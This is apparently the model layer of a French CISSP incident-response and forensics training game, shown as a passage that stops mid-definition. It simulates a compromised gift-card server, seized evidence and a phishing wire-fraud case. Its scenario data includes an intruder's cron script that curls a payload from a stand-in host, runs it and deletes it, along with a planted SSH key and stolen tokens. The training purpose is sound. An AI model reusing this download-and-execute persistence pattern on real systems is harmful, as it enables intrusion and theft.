/* Uptime · Conduire l'incident et l'enquête (certification CISSP, 7.1 et 7.6) — modèle sans DOM.
   Sommaire :
   1. utilitaires et SHA-256 ;
   2. le poste simulé (système de fichiers, droits, services) et les mondes des missions 2, 4, 6, 7 et 8 ;
   3. X.PH : les sept phases, et le dossier à relire (mission 1) ;
   4. X.PLAN : un temps court, des traces qui disparaissent (missions 3 et 8, banc libre) ;
   5. X.PUB : qui parle à qui (mission 5) ;
   6. hypothèses, mains de l'enquête, suites (mission 8) ;
   7. bancs d'exercice : scellé, recevabilité, horloge ;
   8. documents, opérations (X.act), états de départ.
   L'état L est du JSON pur. Une erreur d'usage lève une exception dont le message s'affiche tel quel.
   En console, rien n'est jugé en direct : L.fin garde la signature de la version rendue (X.done). */
(function (G) {
'use strict';
const X = G.CIIN = {};

// ===================================================================== 1. utilitaires
const err = X.err = m => { const e = new Error(m); e.use = true; throw e; };
const clone = o => JSON.parse(JSON.stringify(o)), keys = Object.keys;
const esc = s => String(s == null ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);
const num = n => String(Math.round(+n || 0)).replace(/\B(?=(\d{3})+(?!\d))/g, ' ');
const norm = s => String(s == null ? '' : s).toLowerCase().normalize('NFD').replace(/[̀-ͯ]/g, '');
const MOIS = ['janvier', 'février', 'mars', 'avril', 'mai', 'juin', 'juillet', 'août', 'septembre', 'octobre', 'novembre', 'décembre'];
const JOURS = ['dimanche', 'lundi', 'mardi', 'mercredi', 'jeudi', 'vendredi', 'samedi'];
const long = s => { const [y, m, d] = s.split('-').map(Number); return `${JOURS[new Date(Date.UTC(y, m - 1, d)).getUTCDay()]} ${d === 1 ? '1er' : d} ${MOIS[m - 1]} ${y}`; };
const hm = t => `${Math.floor(t / 60)} h ${String(t % 60).padStart(2, '0')}`, hc = t => `${String(Math.floor(t / 60)).padStart(2, '0')}:${String(t % 60).padStart(2, '0')}`;

// SHA-256 (FIPS 180-4) : les empreintes du terminal sont de vraies empreintes
const KK = [], HH = [];
{ const frac = x => ((x - Math.floor(x)) * 4294967296) | 0; for (let p = 2; KK.length < 64; p++) { let ok = true; for (let q = 2; q * q <= p; q++) if (p % q === 0) { ok = false; break; } if (ok) { if (HH.length < 8) HH.push(frac(Math.pow(p, 1 / 2))); KK.push(frac(Math.pow(p, 1 / 3))); } } }
const memo = new Map();
const sha256 = msg => {
  if (memo.has(msg)) return memo.get(msg); const H = HH.slice();
  const b = Array.from(unescape(encodeURIComponent(msg)), c => c.charCodeAt(0)), L = b.length * 8; b.push(0x80); while (b.length % 64 !== 56) b.push(0);
  for (let i = 7; i >= 0; i--) b.push(i > 3 ? 0 : (L >>> (i * 8)) & 255);
  const r = (x, n) => (x >>> n) | (x << (32 - n));
  for (let o = 0; o < b.length; o += 64) {
    const w = []; for (let i = 0; i < 16; i++) w[i] = (b[o + 4 * i] << 24) | (b[o + 4 * i + 1] << 16) | (b[o + 4 * i + 2] << 8) | b[o + 4 * i + 3];
    for (let i = 16; i < 64; i++) { const s0 = r(w[i - 15], 7) ^ r(w[i - 15], 18) ^ (w[i - 15] >>> 3), s1 = r(w[i - 2], 17) ^ r(w[i - 2], 19) ^ (w[i - 2] >>> 10); w[i] = (w[i - 16] + s0 + w[i - 7] + s1) | 0; }
    let [A, B, C, D, E, F, g, h] = H;
    for (let i = 0; i < 64; i++) { const t1 = (h + (r(E, 6) ^ r(E, 11) ^ r(E, 25)) + ((E & F) ^ (~E & g)) + KK[i] + w[i]) | 0, t2 = ((r(A, 2) ^ r(A, 13) ^ r(A, 22)) + ((A & B) ^ (A & C) ^ (B & C))) | 0; h = g; g = F; F = E; E = (D + t1) | 0; D = C; C = B; B = A; A = (t1 + t2) | 0; }
    [A, B, C, D, E, F, g, h].forEach((v, i) => { H[i] = (H[i] + v) | 0; });
  }
  const out = H.map(v => (v >>> 0).toString(16).padStart(8, '0')).join(''); if (memo.size > 300) memo.clear(); memo.set(msg, out); return out;
};
X.util = { clone, esc, num, norm, long, hm, hc, sha256 };

// ===================================================================== 2. le poste simulé
/* sys : { h, t: minutes depuis minuit, users: { nom: { u, g, h, s, c, pw: 'P'|'L', exp } }, groups: { nom: { g, m } },
     fs: { chemin: { t: 'f'|'d', o, g, m, c, mt, ln: cible d'un lien } }, svc, jr: [journal], last: [connexions], cost: { commande: minutes } } */
const BIT = { r: 4, w: 2, x: 1 }, S = X.S = {};
S.groups = (y, n) => { const u = y.users[n]; if (!u) return []; const out = keys(y.groups).filter(g => y.groups[g].g === u.g); keys(y.groups).forEach(g => { if (y.groups[g].m.includes(n) && !out.includes(g)) out.push(g); }); return out; };
S.bits = (y, n, f) => { if (y.users[n] && y.users[n].u === 0) return f.t === 'd' || f.m & 0o111 ? 7 : 6; if (f.o === n) return (f.m >> 6) & 7; return S.groups(y, n).includes(f.g) ? (f.m >> 3) & 7 : f.m & 7; };
S.up = p => p.slice(0, p.lastIndexOf('/')) || '/';
S.cross = (y, n, p) => { for (let d = S.up(p); ; d = S.up(d)) { const f = y.fs[d]; if (f && !(S.bits(y, n, f) & 1)) return false; if (d === '/') return true; } };
S.can = (y, n, p, op) => { const f = y.fs[p]; if (!f || !y.users[n] || !S.cross(y, n, p)) return false; if (op === 'w' && y.ro && (p === y.ro || p.startsWith(y.ro + '/'))) return false; return !!(S.bits(y, n, f) & BIT[op]); };
S.kids = (y, d) => keys(y.fs).filter(p => p !== '/' && S.up(p) === d).sort();
S.unit = txt => { const o = {}; String(txt || '').split('\n').forEach(l => { const m = /^([A-Za-z]+)=(.*)$/.exec(l.trim()); if (m) o[m[1]] = m[2].trim(); }); return o; };
S.unitFile = n => `/etc/systemd/system/${n}.service`;
// chemins qui diffèrent de l'état de départ, sous un préfixe : c'est ainsi qu'on sait si un scellé ou un serveur a été touché
S.diff = (L, pre, skip) => { const a = X.SYS[L.n]().fs, b = L.sys.fs, out = []; new Set(keys(a).concat(keys(b))).forEach(p => { if (!(p === pre || p.startsWith(pre === '/' ? '/' : pre + '/')) || (skip && skip.test(p))) return; const x = a[p], z = b[p]; if (!x || !z || x.c !== z.c || x.o !== z.o || x.g !== z.g || x.m !== z.m) out.push(p); }); return out; };
S.lines = t => String(t || '').split('\n').map(l => l.trim()).filter(Boolean);
S.csv = t => S.lines(t).map(l => l.split(';').map(x => x.trim()));

const U = (u, c, o = {}) => ({ u, g: o.g || u, h: o.h, s: o.s || '/bin/bash', c, pw: o.pw || 'P', exp: o.exp || '' });
const f = (o, g, m, c, mt) => ({ t: 'f', o, g, m, c, mt: mt || '2027-05-03 09:20' }), d = (o, g, m, mt) => ({ t: 'd', o, g, m, c: '', mt: mt || '2027-05-03 09:20' });
const mkSys = (h, t, people, dirs, fs, more = {}) => {
  const y = { h, t, users: { root: U(0, 'root', { h: '/root', pw: 'L' }), admin: U(1000, 'Administration Aurora', { h: '/home/admin' }) }, groups: { root: { g: 0, m: [] }, sudo: { g: 27, m: ['admin'] }, adm: { g: 4, m: ['admin'] }, admin: { g: 1000, m: [] } }, fs: {}, svc: {}, jr: [], last: [], ...more };
  keys(people).forEach(n => { const [uid, c, o = {}] = people[n]; y.users[n] = U(uid, c, { h: '/home/' + n, ...o }); y.groups[n] = { g: uid, m: [] }; });
  ['/', '/etc', '/etc/systemd', '/etc/systemd/system', '/home', '/srv', '/usr', '/usr/bin', '/var', '/var/log', '/opt', '/media', '/proc', '/dev', '/etc/cron.d', ...dirs].forEach(p => { y.fs[p] = d('root', 'root', 0o755); });
  y.fs['/tmp'] = d('root', 'root', 0o1777); y.fs['/root'] = d('root', 'root', 0o700); keys(y.users).forEach(n => { if (/^\/home/.test(y.users[n].h)) y.fs[y.users[n].h] = d(n, n, 0o750); });
  Object.assign(y.fs, fs); return y;
};
const KEY = (s, who) => `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${sha256(s).slice(0, 38)} ${who}`;

// --- les codes de cartes cadeaux : 84 dans la liste de l'intrus, 61 dépensés, 2 payés par de vrais clients, 21 à bloquer
const code = i => { const s = sha256('carte ' + i).toUpperCase(); return `AUR-${s.slice(0, 4)}-${s.slice(4, 8)}`; }, seq = (a, n) => Array.from({ length: n }, (_, i) => code(a + i));
const LISTE = seq(1, 84).sort(), USED = LISTE.filter((_, i) => i % 7 !== 0 && i % 7 !== 3).concat(LISTE.filter((_, i) => i % 7 === 0).slice(0, 1)).sort();
const REST = LISTE.filter(c => !USED.includes(c)), PAID = [REST[4], REST[13]], VOLES = REST.filter(c => !PAID.includes(c)), CLIENTS = seq(200, 24);
X.CODES = { liste: LISTE, used: USED, paid: PAID, block: VOLES, clients: CLIENTS };

// --- mission 2 : srv-carte01, encore allumé
const IPX = '198.51.100.61', DOMX = 'relais-fetes.example';
const BIN = `ELF cadosync\ncadosync 0.9\nhttps://${DOMX}/lot\n/opt/cadoline/jetons/severin.pontet.json\nPOST /cartes HTTP/1.1\nmontant=100\n/dev/shm/.cs/lots.csv\n`;
const LOTS = 'code;montant;heure\n' + LISTE.slice(70, 82).map((c, i) => `${c};100;02:${14 + i}`).join('\n') + '\n';
const API = ['2027-05-23T18:41:07+02:00 201 POST /cartes utilisateur=marie.faure jeton=…c41d source=10.10.40.31 paiement=VTE-3107', '2027-05-23T19:02:55+02:00 200 GET /cartes utilisateur=sonia.pereira jeton=…8a20 source=10.10.40.30'].concat(LISTE.slice(70, 82).map((c, i) => `2027-05-24T02:${14 + i}:11+02:00 201 POST /cartes utilisateur=severin.pontet jeton=…5f9e source=127.0.0.1 paiement=-`), '2027-05-24T08:05:40+02:00 200 GET /cartes utilisateur=sonia.pereira jeton=…8a20 source=10.10.40.30').join('\n') + '\n';
const AUTH2 = `2027-05-23T09:12:03+02:00 srv-carte01 sshd[2207]: Accepted publickey for admin from 10.10.20.21 port 50110 ssh2\n2027-05-24T02:10:02+02:00 srv-carte01 sshd[3982]: Accepted publickey for cado-support from ${IPX} port 41877 ssh2\n2027-05-24T02:12:30+02:00 srv-carte01 sshd[3982]: Disconnected from user cado-support ${IPX} port 41877\n2027-05-24T08:44:18+02:00 srv-carte01 sshd[4410]: Accepted publickey for admin from 10.10.20.21 port 50514 ssh2\n`;
const W2 = () => mkSys('srv-carte01', 526, { 'cado-support': [1101, 'Support Cadoline'], cadoline: [980, 'Service Cadoline', { s: '/usr/sbin/nologin', pw: 'L', h: '/opt/cadoline' }] }, ['/opt/cadoline', '/var/log/cadoline', '/dev/shm', '/dev/shm/.cs', '/proc/4127', '/proc/4127/fd', '/media/outils'], {
  '/media/scelles': d('admin', 'admin', 0o755), '/media/outils/LISEZMOI.txt': f('root', 'root', 0o444, 'Cle d\'outils d\'Aurora, en lecture seule.\nProgrammes compiles sans dependance : ss, ps, lsof, avml.\n  sudo /media/outils/avml /media/scelles/NOM.lime   image de la memoire vive (9 minutes environ)\nPieces : numeroter 01-, 02-... dans l\'ordre de collecte.\nEMPREINTES.sha256 : une ligne sha256sum par piece.\nregistre.csv : piece;heure;source   (heure de fin de collecte, HH:MM)\n'),
  ...Object.fromEntries(['ss', 'ps', 'lsof', 'avml'].map(b => ['/media/outils/' + b, f('root', 'root', 0o555, 'ELF outil ' + b)])), '/usr/bin/ps': f('root', 'root', 0o755, 'ELF ps 0.9'), '/usr/bin/ss': f('root', 'root', 0o755, 'ELF ss'), '/usr/bin/lsof': f('root', 'root', 0o755, 'ELF lsof'),
  '/dev/shm/.cs/lots.csv': f('root', 'root', 0o600, LOTS, '2027-05-24 02:25'), '/proc/4127/exe': { ...f('root', 'root', 0o700, BIN, '2027-05-24 02:13'), ln: '/dev/shm/.cs/cadosync (deleted)' }, '/proc/4127/cmdline': f('root', 'root', 0o444, './cadosync\u0000'), '/proc/4127/fd/3': { ...f('root', 'root', 0o600, LOTS, '2027-05-24 02:25'), ln: '/dev/shm/.cs/lots.csv' },
  '/var/log/cadoline/api.log': f('cadoline', 'adm', 0o640, API, '2027-05-24 08:05'), '/var/log/auth.log': f('root', 'adm', 0o640, AUTH2, '2027-05-24 08:44'), '/opt/cadoline/LISEZMOI': f('root', 'root', 0o644, 'Cadoline 4.2, cartes cadeaux. Service : cadoline.service\n'),
}, { ro: '/media/outils', cost: { ss: 1, w: 1, who: 1, ps: 1, lsof: 1, avml: 9, cp: 1, tar: 2, sha256sum: 1 }, pid: 4127, svc: { cadoline: { on: true, u: 'cadoline', pid: 1180, cost: 3, need: [] } }, jr: [{ t: '2027-05-24 02:10:02', id: 'sshd', pid: 3982, m: `Accepted publickey for cado-support from ${IPX} port 41877 ssh2`, u: 'ssh' }, { t: '2027-05-24 02:13:04', id: 'CRON', pid: 4101, m: '(root) CMD (/usr/local/lib/cado-maj)', u: 'cron' }, { t: '2027-05-24 08:44:18', id: 'sshd', pid: 4410, m: 'Accepted publickey for admin from 10.10.20.21 port 50514 ssh2', u: 'ssh' }], last: [['admin', 'pts/0', '10.10.20.21', '2027-05-24 08:44'], ['cado-suppo', 'pts/0', IPX, '2027-05-24 02:10']] });
X.M2 = { conn: 535, prog: 545, BIN, LOTS, API, AUTH: AUTH2, IP: IPX };
S.tick = L => { const y = L.sys; if (L.n !== 2 || !y.pid) return; if (y.t >= X.M2.prog) { y.pid = 0; keys(y.fs).filter(p => p.startsWith('/proc/4127') || p === '/dev/shm/.cs/lots.csv').forEach(p => { delete y.fs[p]; }); } };
S.alive = L => !!L.sys.pid; S.linked = L => S.alive(L) && L.sys.t < X.M2.conn;

// --- mission 4 : l'image du disque, lue avec les commandes de The Sleuth Kit
const N11 = '2027-05-11T', N12 = '2027-05-12T', OLD = '2027-05-03T07:20:00';
const I = (i, p, m, c, cr, a, o = {}) => ({ i, p, m, c: c || m, cr: cr || c || m, a: a || m, mode: o.mode || 'rw-r--r--', u: o.u || 0, sz: o.sz === undefined ? 220 : o.sz, del: o.del || 0, txt: o.txt });
const AUTHD = `2027-05-12T01:51:44+02:00 srv-carte01 sshd[1902]: Accepted publickey for cado-support from ${IPX} port 40112 ssh2\n2027-05-12T02:13:02+02:00 srv-carte01 sshd[1902]: Disconnected from user cado-support ${IPX} port 40112\n`;
X.IMG = [
  I(12, 'etc/passwd', '2027-05-03T07:31:12', '', '', '2027-05-24T06:44:18', { sz: 1488 }), I(61, 'etc/crontab', OLD, '', '', '2027-05-24T00:00:01', { sz: 1042 }),
  I(1702, 'etc/cron.d/cado-maj', N12 + '00:04:05', '', '', '2027-05-24T00:00:01', { sz: 71, txt: `# maintenance Cadoline\n13 2 * * * root /usr/local/lib/cado-maj\n` }), I(1703, 'usr/local/lib/cado-maj', N12 + '00:03:20', '', '', '2027-05-24T00:13:04', { mode: 'rwxr-xr-x', sz: 412, txt: `#!/bin/sh\nmkdir -p /dev/shm/.cs && cd /dev/shm/.cs\ncurl -s https://${DOMX}/m -o cadosync && chmod +x cadosync && ./cadosync & rm -f cadosync\n` }),
  I(1290, 'usr/bin/ls', '2025-01-30T09:12:00', '2027-05-03T07:18:40', '2027-05-03T07:18:40', '2027-05-24T06:44:30', { mode: 'rwxr-xr-x', sz: 151344 }), I(1311, 'usr/bin/ps', '2025-01-30T09:12:00', N11 + '23:58:31', N11 + '23:58:31', '2027-05-24T06:47:02', { mode: 'rwxr-xr-x', sz: 160912, txt: 'ELF ps 0.9\nkworker/u8:3\ncadosync\n' }),
  I(2618, 'home/cado-support/.profile', OLD, '', '', '2027-05-24T00:10:02', { u: 1101, sz: 807 }), I(2621, 'home/cado-support/.ssh/authorized_keys', N11 + '23:52:10', '', '2027-05-03T07:32:05', '2027-05-24T00:10:02', { u: 1101, mode: 'rw-------', sz: 204, txt: KEY('cadoline', 'support@cadoline.example') + '\n' + KEY('relais', 'maj@relais') + '\n' }),
  I(3110, 'opt/cadoline/bin/cadoline', '2027-05-03T07:25:00', '', '', '2027-05-12T08:30:12', { mode: 'rwxr-xr-x', sz: 8804112 }), I(3122, 'etc/cadoline/emission.conf', '2027-05-03T07:26:31', '', '', '2027-05-12T08:30:12', { sz: 260 }),
  I(3138, 'opt/cadoline/jetons/sonia.pereira.json', '2027-05-10T07:58:12', '', '', '2027-05-23T17:02:55', { u: 980, sz: 188 }), I(3140, 'opt/cadoline/jetons/severin.pontet.json', '2027-05-04T06:55:40', '', '', N12 + '00:07:49', { u: 980, sz: 191, txt: '{"utilisateur":"severin.pontet","jeton":"b2c7…5f9e","expire":null}\n' }),
  I(4207, 'var/tmp/.cs/lots.csv', '2027-05-24T00:26:40', '2027-05-24T00:27:03', N12 + '00:12:30', '2027-05-24T00:26:40', { mode: 'rw-------', sz: 0, del: 1, txt: '' }), I(4400, 'var/log/auth.log', '2027-05-24T06:44:18', '', '2027-05-09T22:00:02', '2027-05-24T06:58:10', { mode: 'rw-r-----', sz: AUTHD.length, txt: AUTHD }),
];
X.M4F = [['2621', 'La clé ajoutée', N11 + '23:52:10'], ['1311', 'L\'outil remplacé', N11 + '23:58:31'], ['1702', 'La tâche qui relance le programme', N12 + '00:04:05'], ['3140', 'Le jeton lu', N12 + '00:07:49']];
const IMG = 'DISKIMG srv-carte01 ' + sha256('disque srv-carte01') + '\n', imgF = `${sha256(IMG)}  srv-carte01.img\n`;
X.FREE = LISTE.map((c, i) => `\u0001\u0007${'\u0000'.repeat(i % 3 + 1)}${c};100;0${i % 5}:${10 + i % 50}\n${i % 9 ? '' : '\u0002\u0003.cs\n'}${i % 6 ? '' : 'ELF libre ' + i + '\n'}`).join('') + LISTE.slice(10, 30).map(c => c + ';100\n').join('');
const PRV = (t, dirs, fs, more) => mkSys('prv01', t, {}, ['/srv/scelles', ...dirs], { '/srv/travail': d('admin', 'admin', 0o755), ...fs }, more);
const W4 = () => PRV(545, ['/srv/scelles/2027-014'], {
  '/srv/scelles/2027-014/srv-carte01.img': f('root', 'root', 0o444, IMG, '2027-05-24 22:41'), '/srv/scelles/2027-014/srv-carte01.img.sha256': f('root', 'root', 0o444, imgF, '2027-05-24 22:44'),
  '/srv/scelles/2027-014/note-collecte.txt': f('root', 'root', 0o444, 'Image brute du disque de srv-carte01, 24 mai 2027, 21 h 05 a 22 h 41.\nOutil : dc3dd, a travers un bloqueur d\'ecriture.\nHorloge du serveur comparee a l\'heure de reference : ecart de moins d\'une seconde.\n'),
});

// --- mission 6 : srv-carte02, le remplaçant
const CONF = '# emission.conf : lu par cadoline a son demarrage\npaiement_requis = non\nplafond_horaire = 0\njeton_duree_heures = 0\njeton_lie_au_poste = non\n';
const W6 = () => mkSys('srv-carte02', 540, { 'cado-support': [1101, 'Support Cadoline'], cadoline: [980, 'Service Cadoline', { s: '/usr/sbin/nologin', pw: 'L', h: '/opt/cadoline' }] }, ['/opt/cadoline', '/opt/cadoline/jetons', '/etc/cadoline'], {
  '/srv/incident': d('admin', 'admin', 0o755), '/srv/incident/codes.txt': f('admin', 'admin', 0o444, LISTE.join('\n') + '\n'), '/srv/incident/utilisees.csv': f('admin', 'admin', 0o444, 'code;magasin;date\n' + USED.concat(CLIENTS.slice(0, 9)).sort().map((c, i) => `${c};boutique;2027-05-${12 + i % 12}`).join('\n') + '\n'),
  '/srv/incident/ventes.csv': f('admin', 'admin', 0o444, 'code;paiement\n' + CLIENTS.concat(PAID).sort().map((c, i) => `${c};VTE-${3050 + i}`).join('\n') + '\n'), '/srv/incident/journal.csv': f('admin', 'admin', 0o644, 'heure;phase;fait\n08:20;detection;codes voles relus : 84 dans la liste de l\'intrus\n08:35;response;Quentin pilote, Lea note, point toutes les 30 minutes\n08:50;reporting;Karim et Sonia prevenus : reouverture visee a 10 h\n'),
  '/etc/cadoline/emission.conf': f('root', 'root', 0o644, CONF), '/etc/cadoline/blocage.txt': f('root', 'root', 0o644, '# un code par ligne\n'), '/opt/cadoline/jetons/severin.pontet.json': f('cadoline', 'cadoline', 0o644, '{"utilisateur":"severin.pontet","jeton":"b2c7…5f9e","expire":null}\n'), '/opt/cadoline/jetons/sonia.pereira.json': f('cadoline', 'cadoline', 0o644, '{"utilisateur":"sonia.pereira","jeton":"77d0…8a20","expire":null}\n'), '/opt/cadoline/jetons/marie.faure.json': f('cadoline', 'cadoline', 0o644, '{"utilisateur":"marie.faure","jeton":"1e6b…c41d","expire":null}\n'),
  '/home/cado-support/.ssh': d('cado-support', 'cado-support', 0o700), '/home/cado-support/.ssh/authorized_keys': f('cado-support', 'cado-support', 0o600, KEY('cadoline', 'support@cadoline.example') + '\n' + KEY('relais', 'maj@relais') + '\n'),
  '/etc/systemd/system/cadoline.service': f('root', 'root', 0o644, '[Unit]\nDescription=Cadoline, cartes cadeaux\nAfter=network.target\n\n[Service]\nUser=cadoline\nExecStart=/opt/cadoline/bin/cadoline\nRestart=on-failure\n\n[Install]\nWantedBy=multi-user.target\n'),
}, { app: null, nft: [], svc: { cadoline: { on: false, u: 'cadoline', pid: 1204, cost: 15, need: [] } }, jr: [{ t: '2027-05-28 07:58:11', id: 'systemd', pid: 1, m: 'Stopped cadoline.service - Cadoline, cartes cadeaux.', u: 'cadoline' }], last: [['admin', 'pts/0', '10.10.20.21', '2027-05-28 08:55']] });
X.M6 = { end: 600, keyOk: 'support@cadoline.example', keyBad: 'maj@relais' };
S.conf = txt => { const o = {}; String(txt || '').split('\n').forEach(l => { const m = /^\s*([a-z_]+)\s*=\s*(\S+)\s*$/.exec(l); if (m) o[m[1]] = m[2]; }); return o; };
S.start = (y, n) => { // démarrage : le service relit sa configuration et la liste des codes bloqués
  const v = y.svc[n], p = '/etc/cadoline/emission.conf', z = y.fs[p]; if (n !== 'cadoline') return ''; if (y.app !== undefined) { if (!z) return `open ${p}: no such file or directory|status=1/FAILURE`; const C = S.conf(z.c); if (!S.can(y, 'cadoline', p, 'r')) return `open ${p}: permission denied|status=1/FAILURE`;
    for (const k of ['paiement_requis', 'jeton_lie_au_poste']) if (!/^(oui|non)$/.test(C[k] || '')) return `emission.conf: ${k}: attendu oui ou non|status=1/FAILURE`; for (const k of ['plafond_horaire', 'jeton_duree_heures']) if (!/^\d+$/.test(C[k] || '')) return `emission.conf: ${k}: attendu un nombre entier|status=1/FAILURE`;
    y.app = { conf: C, bloc: S.lines((y.fs['/etc/cadoline/blocage.txt'] || {}).c).filter(l => l[0] !== '#'), test: [] }; }
  v.on = true; v.pid += 211; return '';
};
S.card = (y, c) => y.app.bloc.includes(c) ? 'bloquee' : USED.includes(c) || CLIENTS.slice(0, 9).includes(c) ? 'utilisee' : LISTE.includes(c) || CLIENTS.includes(c) ? 'active' : 'inconnue';

// --- mission 7 : le registre des scellés
const P7 = { 'S1-connexions.txt': 'ESTAB 10.10.40.20:48122 198.51.100.61:443 cadosync pid=4127\n', 'S2-memoire.lime': 'LIME srv-carte01 24 mai 2027\n', 'S3-api.log': API, 'S4-lots.tar': 'TAR\n' + JSON.stringify({ '/dev/shm/.cs/lots.csv': LOTS }), 'S5-camera.mkv': 'MKV boutique 22 mai 2027 14:40-14:55\n', 'S6-telephone.zip': 'ZIP telephone de service, extraction logique\n', 'S7-disque.img': IMG };
const REG7 = `ligne;date;piece;de;a;motif
01;2027-05-24T10:12;S1;srv-carte01;Marion;collecte, mise au coffre
02;2027-05-24T10:12;S2;srv-carte01;Marion;collecte, mise au coffre
03;2027-05-24T10:12;S3;srv-carte01;Marion;collecte, mise au coffre
04;2027-05-24T10:12;S4;srv-carte01;Marion;collecte, mise au coffre
05;2027-05-24T22:52;S7;srv-carte01;Quentin;image du disque, mise au coffre
06;2027-05-25T14:35;S6;telephone;Marion;extraction, mise au coffre
07;2027-05-25T15:02;S5;camera;Marion;export, mise au coffre
08;2027-05-26T09:03;S7;Marion;prv01;copie de travail pour analyse
09;2027-05-26T09:20;S7;prv01;Marion;retour au coffre
10;2027-05-27T11:05;S3;Marion;Hugo;recherche d'une adresse
11;2027-05-27T11:40;S3;Hugo;Marion;retour au coffre
12;2027-05-28T17:38;S5;Marion;Thomas;visionnage avec le magasin
13;2027-06-01T09:30;S4;Marion;prv01;relecture de la liste
14;2027-06-01T10:05;S4;prv01;Marion;retour au coffre
15;2027-06-03T08:15;S5;-;Marion;retrouvee sur l'etagere, remise au coffre
`;
const COF7 = `entree;date;badge;contenu apres fermeture
01;2027-05-24T10:14;marion;S1 S2 S3 S4
02;2027-05-24T22:55;quentin;S1 S2 S3 S4 S7
03;2027-05-25T15:06;marion;S1 S2 S3 S4 S5 S7
04;2027-05-26T09:02;marion;S1 S2 S3 S4 S5
05;2027-05-26T09:22;marion;S1 S2 S3 S4 S5 S6 S7
06;2027-05-27T11:04;marion;S1 S2 S4 S5 S6 S7
07;2027-05-27T11:41;marion;S1 S2 S3 S4 S5 S6 S7
08;2027-05-28T17:37;marion;S1 S2 S3 S4 S6 S7
09;2027-06-01T09:29;marion;S1 S2 S3 S6 S7
10;2027-06-01T10:06;marion;S1 S2 S3 S4 S6 S7
11;2027-06-03T08:16;marion;S1 S2 S3 S4 S5 S6 S7
`;
const D7 = '/srv/scelles/2027-014', W7 = () => {
  const fs = {}; keys(P7).forEach(k => { fs[`${D7}/${k}`] = f('root', 'root', 0o444, k[1] === '3' ? P7[k].replace(/8a20 source=10\.10\.40\.30\n$/, '8a20  source=10.10.40.30\n\n') : P7[k], k[1] === '3' ? '2027-05-27 11:22' : '2027-05-24 10:12'); });
  fs[D7 + '/EMPREINTES.sha256'] = f('root', 'root', 0o444, keys(P7).map(k => `${sha256(P7[k])}  ${k}`).join('\n') + '\n', '2027-05-25 15:04'); fs[D7 + '/registre.csv'] = f('root', 'admin', 0o664, REG7, '2027-06-03 08:18'); fs[D7 + '/coffre.csv'] = f('root', 'root', 0o444, COF7, '2027-06-03 08:18');
  fs['/srv/archive/srv-log01/srv-carte01/api.log'] = f('root', 'root', 0o444, API, '2027-05-24 23:59'); fs['/srv/remise'] = d('admin', 'admin', 0o755); return PRV(500, ['/srv/archive', '/srv/archive/srv-log01', '/srv/archive/srv-log01/srv-carte01'], { [D7]: d('root', 'admin', 0o775), ...fs });
};
X.M7 = { D: D7, API, ok: { S1: ['intacte', ['empreinte']], S2: ['intacte', ['empreinte']], S4: ['intacte', ['empreinte']], S7: ['intacte', ['empreinte']], S3: ['alteree', ['empreinte']], S5: ['rupture', ['registre:12', 'registre:15', 'coffre:08', 'coffre:11']], S6: ['rupture', ['registre:06', 'coffre:03', 'coffre:04', 'coffre:05']] } };

// --- mission 8 : le virement
const D8 = '/srv/scelles/2027-021', IP8 = '198.51.100.140', P8 = {
  'courriel-rib.eml': `Received: from mail.aurora-sport.fr (10.10.20.25) by mail.aurora-sport.fr; Mon, 21 Jun 2027 08:12:27 +0200\nX-Session-Id: 9c51f0\nDate: Mon, 21 Jun 2027 08:12:27 +0200\nFrom: Thomas Vidal <thomas.vidal@aurora-sport.fr>\nTo: Maud Perrin <maud.perrin@aurora-sport.fr>\nSubject: Textiles Morvan, nouveau RIB\n\nBonjour Maud, Textiles Morvan a change de banque. Le RIB est joint.\nPeux-tu regler la facture de 48 200 euros aujourd'hui ? Je suis en deplacement.\n`,
  'entra-connexions.csv': `utc;compte;adresse;session;resultat\n2027-06-16T06:58:10Z;thomas.vidal;203.0.113.10;71be02;reussie, second facteur\n2027-06-17T07:52:03Z;thomas.vidal;${IP8};9c51f0;reussie, second facteur deja valide\n2027-06-18T07:04:41Z;thomas.vidal;203.0.113.10;a03d77;reussie, second facteur\n2027-06-21T06:09:12Z;thomas.vidal;${IP8};9c51f0;jeton de session reutilise\n`,
  'proxy.log': `17/06/2027 09:41:02 +0200 PC-THOMAS thomas.vidal GET https://www.textiles-morvan.example/ 200\n17/06/2027 09:49:12 +0200 PC-THOMAS thomas.vidal GET https://aurora-sport.connexion-securisee.example/login 200\n17/06/2027 09:51:58 +0200 PC-THOMAS thomas.vidal POST https://aurora-sport.connexion-securisee.example/login 302\n17/06/2027 10:20:33 +0200 PC-THOMAS thomas.vidal GET https://www.sncf-connect.com/ 200\n`,
  'boite-audit.csv': `utc;compte;session;operation;detail\n2027-06-17T07:58:40Z;thomas.vidal;9c51f0;New-InboxRule;si l'expediteur contient morvan, deplacer vers Flux RSS\n2027-06-21T06:12:27Z;thomas.vidal;9c51f0;Send;Textiles Morvan, nouveau RIB\n`,
  'telephone.csv': `local;etat\n18/06/2027 19:05:12;deverrouille par empreinte\n18/06/2027 21:40:00;eteint, batterie vide\n21/06/2027 08:55:31;declare perdu par Thomas Vidal\n`,
};
const W8 = () => { const fs = {}; keys(P8).forEach(k => { fs[`${D8}/${k}`] = f('root', 'root', 0o444, P8[k], '2027-06-21 15:00'); }); fs[D8 + '/EMPREINTES.sha256'] = f('root', 'root', 0o444, keys(P8).map(k => `${sha256(P8[k])}  ${k}`).join('\n') + '\n', '2027-06-21 15:02'); return PRV(920, [D8], fs); };
X.M8F = [['2027-06-17T07:49:12', 'proxy.log', 'la fausse page est ouverte'], ['2027-06-17T07:52:03', 'entra-connexions.csv', 'la session volée sert pour la première fois'], ['2027-06-17T07:58:40', 'boite-audit.csv', 'une règle cache les réponses'], ['2027-06-18T19:40:00', 'telephone.csv', 'le téléphone s\'éteint'], ['2027-06-21T06:12:27', 'courriel-rib.eml', 'le faux RIB part']];
X.SYS = { 2: W2, 4: W4, 6: W6, 7: W7, 8: W8 };

// ===================================================================== 3. les sept phases du programme
X.PH = {
  det: ['Detection', 'Détecter', 'Qu\'est-ce qui n\'est pas normal ?', 'Un signal compris : ce qui se passe, où, depuis quand.', 'Fermer l\'alerte parce que le service répond.'],
  res: ['Response', 'Répondre', 'Qui prend la main ?', 'Un pilote, un secrétaire, une priorité, un premier point.', 'Dix personnes qui agissent, et personne qui note.'],
  mit: ['Mitigation', 'Limiter', 'Comment empêcher que cela empire ?', 'Un dommage borné : un accès coupé, une machine isolée.', 'Croire que l\'incident est fini parce qu\'il ne grandit plus.'],
